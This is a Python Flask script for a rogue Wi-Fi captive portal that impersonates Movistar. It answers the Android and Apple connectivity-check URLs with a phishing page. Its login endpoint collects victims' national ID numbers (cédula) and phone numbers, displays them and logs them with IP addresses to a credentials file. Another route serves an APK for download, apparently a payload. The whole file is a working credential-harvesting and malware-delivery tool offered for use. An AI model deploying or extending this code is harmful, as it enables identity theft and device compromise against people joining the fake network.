from flask import Flask, request, send_from_directory
import os, logging, time
from rich.console import Console
from rich.panel import Panel

console = Console()
CREDENTIALS_FILE = "credentials.txt"
GATEWAY_IP = "192.168.50.1"
PORTAL_PORT = 80

def run_flask(shown_connections=None, template_folder=None, index_file=None):
    if shown_connections is None:
        shown_connections = set()
    if template_folder is None:
        template_folder = os.environ.get("TEMPLATE_FOLDER", "templates_portal/Forms/Movistar")
    if index_file is None:
        index_file = os.environ.get("INDEX_FILE", "index.html")

    logging.getLogger('werkzeug').setLevel(logging.ERROR)
    app = Flask(__name__, static_folder=None)

    def register_connection(ip):
        if ip not in shown_connections:
            shown_connections.add(ip)
            console.print(f"[white on red] [+] Portal shown to {ip} [/]", highlight=False)

    # ---------------- Login ----------------
    @app.route("/login", methods=["POST"])
    def login():
        data = request.json
        cedula = data.get("cedula")
        celular = data.get("celular")
        if cedula and celular:
            console.print(
                Panel(f"[bold]Cédula:[/] {cedula}\n[bold]Celular:[/] {celular}",
                      title="[bold green] DATOS INGRESADOS :3[/]", border_style="green"))
            with open(CREDENTIALS_FILE, "a") as f:
                f.write(f"Timestamp: {time.ctime()}, IP: {request.remote_addr}, Cédula: {cedula}, Celular: {celular}\n")
            return {"status": "success"}, 200
        return {"status": "error", "message": "Missing data"}, 400

    # ---------------- Forzar captive portal ----------------
    @app.route("/generate_204")
    @app.route("/connectivitycheck.samsung.com/generate_204")
    @app.route("/connectivitycheck.gstatic.com/generate_204")
    @app.route("/clients3.google.com/generate_204")
    def generate_204():
        register_connection(request.remote_addr)
        return send_from_directory(template_folder, index_file)  # 🔥 Forzamos el portal

    @app.route("/hotspot-detect.html")
    def apple_captive():
        register_connection(request.remote_addr)
        return send_from_directory(template_folder, index_file)

    # ---------------- APK ----------------
    APK_PATH = os.environ.get("APK_PATH", "static/test.apk")
    @app.route("/static/test.apk")
    def download_apk():
        apk_dir = os.path.dirname(APK_PATH)
        apk_file = os.path.basename(APK_PATH)
        return send_from_directory(apk_dir, apk_file, as_attachment=True)

    # ---------------- Catch-all archivos ----------------
    @app.route("/<path:filename>")
    def serve_file(filename):
        full_path = os.path.join(template_folder, filename)
        if os.path.isfile(full_path):
            return send_from_directory(template_folder, filename)
        register_connection(request.remote_addr)
        return send_from_directory(template_folder, index_file)

    # ---------------- Portal principal ----------------
    @app.route("/")
    def show_index():
        register_connection(request.remote_addr)
        return send_from_directory(template_folder, index_file)

    app.run(host="0.0.0.0", port=PORTAL_PORT)
